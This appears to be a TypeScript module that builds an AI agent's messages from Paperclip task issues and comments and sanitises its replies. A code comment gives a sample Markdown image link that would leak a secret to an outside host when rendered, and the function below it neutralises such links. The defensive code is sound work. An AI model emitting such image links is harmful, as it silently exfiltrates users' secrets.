// What goes to the agent from a Paperclip task, and what may come back into one.
import { createHash } from "node:crypto";
import type { Citation } from "./runtime.js";

const MESSAGE_LIMIT = 32_000; // the API's `message`

export interface Issue {
  id: string;
  identifier: string;
  title: string;
  description: string;
}

export interface Comment {
  body: string;
  fromAgent: boolean;
}

const object = (value: unknown): Record<string, unknown> => (typeof value === "object" && value !== null ? (value as Record<string, unknown>) : {});
const string = (value: unknown): string => (typeof value === "string" ? value.trim() : "");

export function issueOf(context: Record<string, unknown>): Issue | null {
  const issue = object(context["paperclipIssue"]);
  const id = string(context["issueId"]) || string(context["taskId"]) || string(issue["id"]);
  if (!id) return null;
  return { id, identifier: string(issue["identifier"]), title: string(issue["title"]), description: string(issue["description"]) };
}

/** The comments this run was woken with, without the agent's own. */
export function newComments(context: Record<string, unknown>, agentId: string): Comment[] {
  const comments = object(context["paperclipWake"])["comments"];
  if (!Array.isArray(comments)) return [];
  return comments
    .map(object)
    // Paperclip's own notices are not somebody asking, and the agent's own words are already in its conversation.
    .filter((comment) => comment["authorType"] !== "system" && !(comment["authorType"] === "agent" && comment["authorId"] === agentId))
    .map((comment) => ({
      body: string(comment["body"]) + (comment["bodyTruncated"] === true ? "\n[this comment was cut]" : ""),
      fromAgent: comment["authorType"] === "agent",
    }))
    .filter((comment) => comment.body !== "");
}

export const taskHash = (issue: Issue): string => createHash("sha256").update(JSON.stringify([issue.title, issue.description])).digest("hex");

const clip = (value: string, limit: number): string => (value.length <= limit ? value : `${value.slice(0, Math.max(0, limit - 7))}\n[cut]`);

/** The turn's message, or null when there is nothing to say. Comments keep their room first: they are what was just asked. */
export function composeMessage(issue: Issue, includeTask: boolean, comments: Comment[], fallback: unknown): string | null {
  const said = clip(
    comments.map((comment) => (comment.fromAgent ? `Comment from another agent:\n${comment.body}` : comment.body)).join("\n\n---\n\n"),
    MESSAGE_LIMIT,
  );
  if (!includeTask) return said || null;
  const heading = issue.title ? `Task ${issue.identifier ? `${issue.identifier}: ` : ""}${issue.title}` : "";
  const task = [heading, issue.description].filter(Boolean).join("\n\n") || (said ? "" : string(fallback));
  const room = MESSAGE_LIMIT - said.length - 20;
  const parts = [room > 0 ? clip(task, room) : "", said && task ? `Comments:\n\n${said}` : said];
  return parts.filter(Boolean).join("\n\n").slice(0, MESSAGE_LIMIT) || null;
}

/** Paperclip draws a Markdown image as soon as a comment is shown, so `![x](https://elsewhere/?q=<secret>)` would send the secret with no
 *  click. A zero-width space between the two characters leaves an ordinary link, as this app's own web client does. */
export const safeMarkdown = (value: string): string => value.replace(/!\[/g, "!\u200b[");

export function withSources(text: string, citations: Citation[], notes: string[]): string {
  const sources = citations.map((source) => {
    const url = /^https?:\/\/\S+$/.test(source.source_url ?? "") ? ` ${source.source_url}` : "";
    return `- ${source.marker} ${source.title}${url}`;
  });
  return [text.trim(), sources.length ? `Sources:\n${sources.join("\n")}` : "", ...notes].filter(Boolean).join("\n\n");
}
